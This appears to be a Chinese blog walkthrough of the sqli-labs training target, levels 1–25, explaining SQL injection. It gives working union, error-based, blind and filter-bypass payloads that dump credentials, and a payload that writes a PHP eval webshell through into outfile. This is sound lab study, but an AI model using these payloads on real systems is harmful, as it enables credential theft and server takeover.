---
title: sqli-labs 靶场重打（Less 1-25）
categories:
  - 2026极客
  - Web
tags:
  - SQL注入
  - 靶场
description: web 靶场
abbrlink: 8d5c6a60
date: 2026-12-29 23:45:00
---

<!-- more -->

- SQL 注入的本质：输入未经过严格过滤，引号提前闭合，语句结构被逃逸改写

## 1. GET 联合注入

### Less 1：闭合判断与联合查询

- 判断注入类型：依次请求 `id=1`、`id=2`、`id=2-1`，观察回显
- **原理**
  - 数字型（无闭合符）：输入会被数据库当作表达式计算，`2-1` 的结果 `1` 作为查询参数，回显与 `id=1` 相同
  - 字符串型（存在闭合符）：MySQL 取字符串中的数字部分参与查询，减号起到截断作用，`2-1` 只截到 `2`，回显与 `id=2` 相同
  - 不使用加号：`+` 在 URL 查询串中会被识别为空格，结果与预期不符
- 判定为字符串型后测试闭合符：常规闭合符有单引号、双引号、圆括号等，逐个尝试
- 多种闭合符组合时，只要命中其中一处，报错信息就会给出完整的闭合方式
- 输入单引号触发报错：

```text
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''1'' LIMIT 0,1' at line 1
```

- **原理**
  - `near` 后的 `''1'' LIMIT 0,1'` 中，第一个引号与最后一个引号配对，第二个引号与倒数第二个引号配对（即后端原有的闭合方式）
  - 输入的单引号与第一个引号凑成一对，原来的闭合符因此失效，后面的引号错位，解析器报语法错误
- 注释后文可用 `-- `、`--+`、`#`，实战中按 WAF 规则替换
- `order by` 枚举列数：`order by` 是独立子句，不需要 `and` 之类的连接词合法化；按不存在的列号排序时报错 `Unknown column '4' in 'order clause'`，由此得知表有三列

```sql
?id=1' order by 3-- -
?id=1' order by 4-- -
```

- 联合查询：后端查询带 `limit 0,1`，只返回一行；把 `id` 换成不存在的值让原查询为空，页面才会回显注入的三列

```sql
?id=1111' union select 1,2,3-- -
```

![联合查询回显位为第 2、3 列](01-union-select.png)

- 回显位为后两列（第 2、3 列），把能够回显的位置替换成查询语句
- 子查询要用括号包裹，否则解析器会把它判为非法符号
- 查库名：`select database()` 得到 `security`
- 查表名：

```sql
?id=-1' union select 1,(select group_concat(table_name) from information_schema.tables where table_schema='security'),3-- -
```

  - `group_concat` 把多行结果拼接成一串，默认以逗号分隔
  - `information_schema` 是 MySQL 自带库，其中的 `tables` 表记录所有库的表名，`table_schema` 列标明所属库，把来源限定为刚查出的当前库即可

- 查 `users` 表的列名：

```sql
?id=-1' union select 1,(select group_concat(column_name) from information_schema.columns where table_name='users'),3-- -
```

- 查用户名与密码：

```sql
?id=-1' union select 1,(select group_concat(username,0x7e,password) from users),3-- -
```

  - 已知表名和列名后直接 `from users` 即可，默认查当前库
  - `0x7e` 是 `~`，用来分隔用户名与密码

### Less 2：数字型

- 数字型注入，无闭合符，直接拼接
- 其余流程同 Less 1

```sql
?id=-1 union select 1,2,3-- -
```

### Less 3：单引号 + 圆括号

- 闭合符为 `')`

```sql
?id=1') union select 1,2,3-- -
```

### Less 4：双引号 + 圆括号

- 闭合符为 `")`

```sql
?id=1") union select 1,2,3-- -
```

## 2. GET 报错注入

### Less 5：报错注入与常用函数

- 登录成功但页面无查询回显，测试闭合符；引发错误后页面回显错误信息（源码走 `else` 分支 `print_r(mysql_error())`），因此采用报错注入
- 报错回显位数有限，用 `substr` 截取（`substr(字符串, 起始位置, 长度)`），或用 `limit` 截取
- `extractvalue(xml_document, xpath_string)`：本意是从 XML 文档中按 XPath 查询节点值；XPath 以 `~`（`0x7e`）等非法字符开头时会报错，并把拼接进去的字符串带在报错信息里
- `updatexml(xml_target, xpath_expr, new_value)`：本意是更新 XML 文档中指定节点的值，原理相同，多一个 `new_value` 参数
- XPath 报错注入涉及的非法字符：

| 字符 | 编码 | 为什么非法 / 报错示例 |
| --- | --- | --- |
| `&` | `0x26` | XPath 保留符号，不能单独出现；如 `ExtractValue('<a>c</a><b/>', '/&a')` 直接触发 `XPATH syntax error: '&a'` |
| `#` | `0x23` | 不是合法 XPath 字符，常见 `concat('#', (payload))` 用来稳定报错 |
| `:` | `0x3a` | 单独出现需要配合轴名称（如 `child::`），否则语法错误；如 `concat(0x3a, (select database()), 0x3a)` |
| `'` 或 `"` | `0x27` / `0x22` | 未闭合的引号破坏 XPath 字符串字面量的语法 |
| `<` 或 `>` | `0x3c` / `0x3e` | 在 XPath 中用于比较，在不完整上下文中（如 `concat('<', (payload))`）造成非法语法 |
| `(` 或 `)` | `0x28` / `0x29` | 括号必须成对且用在函数或分组上下文，单独或错位出现即语法错误 |
| `\|` | `0x7c` | XPath 联合运算符，两侧都需要合法表达式，单独或拼接不当会报错 |
| `*` | `0x2a` | XPath 通配符，在不支持的位置或与非法内容拼接时也会报错 |

- extractvalue 用法：

```sql
?id=1' and extractvalue(1, concat(0x7e, (select database())))-- -
```

- updatexml 用法：

```sql
?id=1' and updatexml(1, concat(0x7e, (select database())), 1)-- -
```

- `floor + rand` 报错：回显 64 位，比前两种多一倍；`rand(0)` 为固定种子，可稳定触发

```sql
?id=1' and (select 1 from (select count(*), concat((select database()), floor(rand(0)*2)) x from information_schema.tables group by x) a)-- -
```

- **原理**
  - 先用 `select 1 from count(*)` 制造足够多的行与随机数，`concat` 把查询结果与 `floor(rand(0)*2)` 拼接后命名为 `x`
  - `group by x` 分组时 `floor(rand(0)*2)` 会被重复计算，前后结果不一致导致键值冲突报错
  - 外层 `from (...) a` 给临时表起别名，防止被 MySQL 判定为冗余子查询优化掉；高版本 MySQL 已弃用这种做法，不常见
- `EXP()` 数值溢出：`exp()` 计算 e 的次方，结果超过 709 即溢出报错；`~` 对任意非数字字符串的 MySQL 转换值（通常为 0）取反，得到超出 709 的极大值

```sql
?id=1' and exp(~(select database()))-- -
```

- `GTID_SUBSET()` 格式非法：本意接收两个参数，判断集合 1 中的 GTID 是否均被集合 2 包含，任一参数为 NULL 则返回 NULL；合法 GTID 集合必须符合固定格式，传入包含查询结果的非法 GTID 即报错带出数据

```sql
?id=1' and gtid_subset(concat(0x7e,(select database()),0x7e),1)-- -
```

- `JSON_KEYS()` 格式校验：MySQL 对 JSON 文档格式做严格校验；本意接收合法 JSON 对象并返回顶层键组成的 JSON 数组，如 `JSON_KEYS('{"a": 1, "b": {"c": 30}}')` 返回 `["a", "b"]`，也接受第二参数 path 返回指定路径下的键；传入包含查询结果的非法 JSON 即报错

```sql
?id=1' and json_keys(concat(0x7e,(select database())))-- -
```

### Less 6：双引号闭合

- 闭合符为双引号 `"`，报错注入流程同 Less 5

```sql
?id=1" and extractvalue(1, concat(0x7e, (select database())))-- -
```

## 3. GET 布尔盲注

### Less 7：布尔判断与写马

- 无报错回显，只能通过页面返回的布尔差异判断，逐个测试闭合符，得到 `'))`
- 题目提示 `use outfile`：联合查询配合 `into outfile` 写一句话木马，前提是知道目标服务器的绝对路径，通常与文件读取配合使用
- 写马 payload：

```sql
?id=1')) union select 1,2,"<?php @eval($_POST['cmd']); ?>" into outfile "C:/.../shell.php"-- -
```

### Less 8：布尔盲注与二分

- 联合查询、报错注入都被无回显挡住，改用布尔盲注
- payload：`ascii(substr((查询语句),1,1))>50`
- **原理**
  - `ascii()` 把字符转成数字再比较，`ord()` 有相同效果
  - ASCII 值范围 0–127，二分最多 7 次可确定一个字符
  - 写脚本循环即可爆破完整信息
- 服务器允许出网时，也可采用 DNSLog 注入外带数据

### Less 9：时间盲注

- 单引号闭合，页面彻底无回显，布尔差异也无法判断，采用时间盲注
- 核心函数是 `sleep()` 与 `if(条件, true, false)`，通过响应时间构造布尔
- payload：

```sql
?id=1' and if(ascii(substr((select database()),1,1))>100,sleep(1),1)-- -
```

- 函数被禁时的替代：
  - `sleep()` 被禁用：用 `benchmark()` 重复计算，或数据表自连接（笛卡尔积）拖慢查询
  - `if()` 被禁用：用 `case when`；比较符自身存在真假差异，也可直接作为 oracle

### Less 10：双引号闭合

- 闭合符为双引号，时间盲注流程同 Less 9

```sql
?id=1" and if(ascii(substr((select database()),1,1))>100,sleep(1),1)-- -
```

## 4. POST 注入

### Less 11：单引号联合查询

- 注入点变为登录表单，单引号闭合，联合查询

### Less 12：双引号 + 圆括号联合查询

- 闭合符为 `")`，联合查询

### Less 13：单引号 + 圆括号报错注入

- 闭合符为 `')`，页面无数据回显但有报错回显，走报错注入

### Less 14：双引号报错注入

- 闭合符为 `"`，走报错注入

### Less 15：单引号布尔盲注

- 闭合符为 `'`，无报错回显，走布尔盲注

### Less 16：双引号 + 圆括号布尔盲注

- 闭合符为 `")`，走布尔盲注

## 5. 注入点变化

### Less 17：用户名过滤，改打密码

- 对用户名做了过滤与检查：
  - `get_magic_quotes_gpc()`（已弃用）：在常规闭合符前加 `\` 转义，gpc 即 get、post、cookie 的缩写
  - `mysql_real_escape_string()`：转义指定的变量
  - `stripslashes()`：去除反斜杠 `\`
  - 最后检查用户名是否存在于数据库中
- 密码输入处无过滤，更改注入点即可

### Less 18：User-Agent

- 注入点为 `User-Agent`，抓包改包后重发

### Less 19：Referer

- 注入点为 `Referer`，抓包改包后重发

### Less 20：Cookie

- 注入点为 cookie；cookie 是登录成功后服务器返回给客户端的，抓返回包改包后发送

## 6. 编码

### Less 21：Cookie Base64 编码

- cookie 经 Base64 编码后展示，闭合符为单引号 + 圆括号
- 拿到 cookie 后先解码，注入后再重新 Base64 编码

### Less 22：Cookie 双引号闭合

- cookie 同样经 Base64 编码，闭合符变为双引号，流程同 Less 21

## 7. 绕过

### Less 23：注释符失效

- 单引号闭合，减号与井号被过滤，注释符失效
- 构造无害语句让 `'1` 闭合多出的单引号，使整句合法：

```sql
?id=-1' union select 1,2,3 or '1'='1
```

### Less 24：用户名注入登录

- 用户名无过滤，`admin'#` 注释掉后续对原密码的判定，直接登录
- 登录后即可修改密码

### Less 25：关键字与字面量过滤

- 过滤 `and`、`or` 与字符串字面量，源码中用替换为空字符串的方式实现
- 绕过方式：
  - 双写关键字
  - `&&` 替换 `and`，`||` 替换 `or`
  - 编码转换
  - 内联注释
